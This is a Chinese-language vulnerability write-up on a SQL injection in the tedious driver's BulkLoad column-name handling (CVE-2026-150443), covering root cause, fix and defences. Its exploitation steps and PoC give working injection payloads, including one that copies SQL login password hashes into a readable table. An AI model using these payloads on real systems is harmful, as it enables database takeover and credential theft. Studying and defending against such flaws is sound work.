---
id: web-nodejs-tedious-bulkload-addcolumn-bracket-identifier-escape-sqli
title: tedious BulkLoad.addColumn 列名 T-SQL 标识符 ] 未转义：列名 `x] nvarchar(100) NULL); WAITFOR DELAY ...; CREATE TABLE ...[z` 提前闭合 [x] 并借尾缀 [z 接住生成器补的 ] 与列定义，经 getTableCreationSql() 的 CREATE TABLE 多语句批执行任意 T-SQL（CVE-2026-150443，20.4.2 以 ]] 转义修复）
type: scenario
domain: web
path: web/nodejs
technique: tedious-bulkload-addcolumn-bracket-identifier-escape-sqli
tags:
- web
- nodejs
- tedious
- sql-injection
- mssql
- tsql
- identifier-escape
- bulkload
- cve-2026-150443
cve:
- CVE-2026-150443
severity: critical
confidence: high
status: verified
created: '2026-12-25'
updated: '2026-12-25'
affected_versions: tedious 1.3.0 至 20.4.1（20.4.2 修复列名转义，补丁 commit 5eac2cb12cb63bea4cbca5d9ec9c6cfc6cccf8d9）
verification:
  verified_by: verifier-V1549
  verified_at: '2026-12-25T19:38:12+08:00'
  notes: 已对照原文与图 05/07/09/12/23 核对：CVE-2026-150443、tedious 1.3.0–20.4.1 与 20.4.2 修复提交、列名 ] 未转义/]] 转义、表名 this.table 拼接、getTableCreationSql 与 INSERT BULK 多语句批差异、Extended Events 与 allowlist 缓解均一致；表名路径 cve 留空符合原文。
url: /docs/web/nodejs/web-nodejs-tedious-bulkload-addcolumn-bracket-identifier-escape-sqli/
draft: false
kb_aliases:
- CVE-2026-150443
- GHSA-24pq-g7mp-w876
- tedious BulkLoad SQL 注入
- tedious 列名注入
- BulkLoad.addColumn SQLi
- getTableCreationSql 注入
- T-SQL 标识符闭合括号逃逸
- delimited identifier bracket escape injection
- MSSQL 列名 SQL 注入
- tedious BulkLoad.addColumn
---

## 一句话结论

Node.js 的 TDS 驱动 tedious 在 `BulkLoad.addColumn(name, ...)` 时把列名直接拼成 `'[' + c.name + ']'`，没有把列名里原有的 `]` 转义成 `]]`；列名来自 CSV 表头/接口字段/用户配置时，payload `x] nvarchar(100) NULL); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_wait(y int, [z` 会用第一个 `]` 提前闭合 `[x]`，用 `nvarchar(100) NULL)` 收尾第一张表，用 `;` 开启第二条语句（WAITFOR / CREATE TABLE / SELECT INTO / DDL），再用尾部 `[z` 正好接住生成器自动补的 `]` + `nvarchar(100) NULL` + 换行 + `)` 保持整段 SQL 合法；只有 `getTableCreationSql()`（CREATE TABLE 普通批）能执行第二条语句，`getBulkInsertSql()`（`insert bulk`）被 SQL Server「Insert bulk cannot be used in a multi-statement batch.」解析期拒绝。CVE-2026-150443，CWE-89，CVSS 3.1 9.8，1.3.0–20.4.1 受影响，20.4.2 新增 quoteIdentifier() 把 `]` 转义为 `]]` 修复（列名路径）。

## 原理

- **T-SQL 分隔标识符的转义规则**：`[` 和 `]` 包住名字，名字中出现 `]` 必须写成 `]]`，否则第一个 `]` 会被当作标识符结束符，后面的内容按 SQL 语法解释。
- **漏洞源码（20.4.1 src/bulk-load.ts）**：`getBulkInsertSql()` 与 `getTableCreationSql()` 都写成 `sql += '[' + c.name + '] ' + (c.type.declaration(c));`，表名也是 `'insert bulk ' + this.table + '('` / `'CREATE TABLE ' + this.table + '(\n'` 直接拼接。
- **payload 的结构（为何末尾要 `[z`）**：生成器会在列名后补一个 `]`、再补 `nvarchar(100) NULL`、一个换行和一个右括号。payload `x] nvarchar(100) NULL); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_wait(y int, [z` 中：`x]` 闭合 `[x]`；`nvarchar(100) NULL)` 结束原 CREATE TABLE 的列定义；`;` 开启第二条语句；末尾未闭合的 `[z` 正好接住生成器补的 `]`，让 `[z] nvarchar(100) NULL` 成为第二张表的末尾列定义，整段 SQL 保持合法。
- **两条生成路径的差异（关键）**：
  - `getTableCreationSql()` 生成 `CREATE TABLE ...`，SQL Server 允许一个 batch 里有多条语句 → `;` 后面的 WAITFOR / CREATE TABLE / SELECT INTO / DDL 被执行。
  - `getBulkInsertSql()` 生成 `insert bulk ...`（`execBulkLoad()` 先发它，再走 TDS `BULK_LOAD` 包）。`INSERT BULK` 要求单独出现，列名 `;` 带出第二条语句时整段 batch 在编译/解析阶段就被拒绝：`Insert bulk cannot be used in a multi-statement batch.`，后面的语句不会进入执行计划。
  - `getColMetaData()` 把列名写进 TDS 的 `COLMETADATA` token，是二进制协议字段，不参与 SQL 解析，`]` 只是数据。
- **影响面**：典型调用方是 CSV/Excel 导入、ETL 同步、报表批量写入和低代码平台的数据连接器——列名常来自外部文件/接口字段/用户配置；导入任务通常需要建临时表或目标表（账号有 CREATE TABLE 权限），列名可控就从「写错字段」升级为「执行任意 T-SQL」（读表、改数、建表、删表、改权限，范围由数据库账号权限决定）。
- **修复**：20.4.2 补丁（commit 5eac2cb12cb63bea4cbca5d9ec9c6cfc6cccf8d9）新增 `function quoteIdentifier(name: string): string { return '[' + name.replace(/]/g, ']]') + ']'; }`，两个生成 SQL 的位置改成 `quoteIdentifier(c.name)`；对同一 payload 输出 `[x]] nvarchar(100) NULL); ...`，整个 payload 成为列名的一部分，`;` 不再有语法意义。注意表名 `this.table` 仍按原样拼接（表名路径另见 [[web-nodejs-tedious-bulkload-table-name-this-table-concat-sqli]]）。
- **边界**：原文实验账号是 SA，所以能 `SELECT name, password_hash INTO dbo.pwned_leak FROM sys.sql_logins`；普通应用账号只能读它有权访问的库、表和视图；该漏洞是应用把不可信列名交给驱动并执行生成 SQL 才成立，不是远程直接打 SQL Server。

## 触发条件

- 应用使用 tedious 的 BulkLoad API（`newBulkLoad()` → `addColumn(name, type, ...)` → `getTableCreationSql()`，再把 SQL 交给 `execSqlBatch()` 或等价执行入口）。
- 至少一个列名（`addColumn` 的 name 参数）可由攻击者影响：CSV/Excel 表头、JSON 接口字段、导入配置、用户自定义字段等。
- 数据库账号有 CREATE TABLE 权限（导入任务常见配置；能执行任意 T-SQL 的程度取决于账号权限）。
- 受影响版本 tedious 1.3.0–20.4.1；20.4.2 起该列名路径被 `]]` 转义堵住。

## 利用步骤

1. 找到把外部表头/字段直接 `addColumn()` 并调用 `getTableCreationSql()` 的导入服务（例如 `POST /import`，请求体带 `columns` 与 `rows`）。
2. 构造列名 payload（以 WAITFOR 时间盲测为例）：
   `x] nvarchar(100) NULL); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_wait(y int, [z`
3. 把该字符串作为 `columns` 中的一项；应用生成（20.4.1）：
   ```
   CREATE TABLE dbo.imported(
   [id] int NOT NULL,
   [x] nvarchar(100) NULL); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_wait(y int, [z] nvarchar(100) NULL
   )
   ```
4. 观察响应时间（约 3 秒）与副作用（`sys.tables` 出现 `pwned_wait`），确认第二条语句执行。
5. 替换第二条语句验证读写能力：`SELECT name, password_hash INTO dbo.pwned_leak FROM sys.sql_logins;`（高权限账号时；普通账号换为有权访问的表/视图），或 `CREATE TABLE` / DDL / 改权限等；
   若走的是 `execBulkLoad()` / `getBulkInsertSql()`，只会得到 `Insert bulk cannot be used in a multi-statement batch.`，不执行后续语句。
6. 20.4.2 上同一 payload 生成的 SQL 变成 `[x]] nvarchar(100) NULL); ...`，第二条语句失效（请求毫秒级返回、表不出现）。

## PoC

原文 PoC（Node.js + SQL Server 实验环境；原文账号为 SA）：

```javascript
// 最小触发：列名来自 CSV 表头
const bulk = conn.newBulkLoad('dbo.imported', (err, rowCount) => {});
for (const name of columns) {
  bulk.addColumn(name, TYPES.NVarChar, { length: 100, nullable: true });
}
const createSql = bulk.getTableCreationSql();
conn.execSqlBatch(new Request(createSql, callback));
```

```
// 列名 payload（WAITFOR 时间盲测）
x] nvarchar(100) NULL); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_wait(y int, [z

// 20.4.1 生成的 CREATE TABLE SQL
CREATE TABLE dbo.imported(
[id] int NOT NULL,
[x] nvarchar(100) NULL); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_wait(y int, [z] nvarchar(100) NULL
)

// 20.4.1 生成的 INSERT BULK SQL（被多语句批规则拒绝）
insert bulk dbo.imported([id] int, [x] nvarchar(100) NULL); WAITFOR DELAY '00:00:03'; CREATE TABLE dbo.pwned_wait(y int, [z] nvarchar(100))
```

```
// HTTP 入口请求体（POST /import）
{"mode":"create","columns":["id","x] nvarchar(100) NULL); CREATE TABLE dbo.pwned_create(y int, [z"],"rows":[]}
// 20.4.1：HTTP 200，createSql 含两条语句，sys.tables 出现 pwned_create
// 20.4.2：createSql 为 [x]] nvarchar(100) NULL); ...，pwned_create 未创建；WAITFOR 请求 20.4.1 约 3.01s 返回，20.4.2 约 0.008s 返回；execBulkLoad() 请求 bulkError："Insert bulk cannot be used in a multi-statement batch."
```

```
// 数据读取 payload（实验为 SA；换成普通账号则受限于其可访问对象）
x] nvarchar(100) NULL); SELECT name, password_hash INTO dbo.pwned_leak FROM sys.sql_logins; CREATE TABLE dbo.pwned_leak2(y int, [z
// 结果：dbo.pwned_leak 3 条记录（sa 等），DATALENGTH(password_hash)=70
```

修复对比（20.4.2）：

```diff
+function quoteIdentifier(name: string): string {
+  return '[' + name.replace(/]/g, ']]') + ']';
+}
-  sql += '[' + c.name + '] ' + (c.type.declaration(c));
+  sql += quoteIdentifier(c.name) + ' ' + (c.type.declaration(c));
```

## 变体与关联

- 表名路径未修：20.4.2 只对列名做了 `quoteIdentifier()`，`newBulkLoad()` 的第一个参数 `this.table` 仍原样拼接进 `'CREATE TABLE ' + this.table + '(\n'`；把文件名/租户名/schema 名/用户输入当表名时，升级后仍能执行第二条语句，见 [[web-nodejs-tedious-bulkload-table-name-this-table-concat-sqli]]。
- 入口差异：同一 payload 走 `execBulkLoad()`/`getBulkInsertSql()` 被 `insert bulk` 多语句批限制挡住（原文化验：`bulkError` 为 `Insert bulk cannot be used in a multi-statement batch.`）；走 `getTableCreationSql()` + `execSqlBatch()` 才能执行后续语句；`getColMetaData()` 走 TDS 二进制 token 不参与 SQL 解析。
- 第二条语句可换：`WAITFOR DELAY`（时间盲测）、`CREATE TABLE`（DDL 证据）、`SELECT ... INTO`（数据外带/落表）；同批多语句也可用于任意 T-SQL（取决于账号权限）。
- 同类型根因（分隔符标识符未转义）不只 T-SQL：MySQL 反引号、PostgreSQL/SQL 标准双引号在拼接标识符时同样要转义内部引号；低代码/导入类应用把用户字段名直接交驱动时可按本模式审计。
- 检测与缓解见 [[defense-detection-tedious-bulkload-sqli-xevents-allowlist-detect-mitigate]]。

## 检测与防御

- **优先修驱动**：升级 tedious 至 20.4.2+（列名 `]]` 转义）；升级后仍需检查 `newBulkLoad()` 表名与 `options.order` 键是否来自固定映射（表名拼接仍是注入面）。
- **应用层**：`addColumn` 的列名与 `newBulkLoad` 的表名都必须按不可信输入处理；用 allowlist 正则（`/^[A-Za-z_][A-Za-z0-9_]{0,127}$/`）校验，列名先映射为内部固定字段名，表名固定，不把原始 CSV 表头直接传进驱动；`ORDER` 键只用固定排序列。标识符不能靠参数化占位符替代。
- **数据库权限**：导入账号只给目标库 CREATE TABLE + INSERT，不给 sysadmin/CONTROL SERVER，不让应用账号读 sys.sql_logins；按导入任务拆账号。
- **检测**：导入接口出现 `WAITFOR`/`CREATE TABLE`/`SELECT ... INTO`；`Insert bulk cannot be used in a multi-statement batch.` 突发报错；响应时间整秒级延迟；SQL Server 侧对 `sys.sql_logins` 的查询；应用日志记录原始列名/表名（失败原因不能只写「导入失败」）；Extended Events 抓 `WAITFOR`/`sys.sql_logins` 见检测卡。
- **WAF 局限**：payload 不是 `' OR 1=1`，而是 `]` + 类型声明 + 分号的合法列名数组，通用 SQL 注入规则帮助有限；应用 allowlist 与数据库权限比 WAF 更可靠。
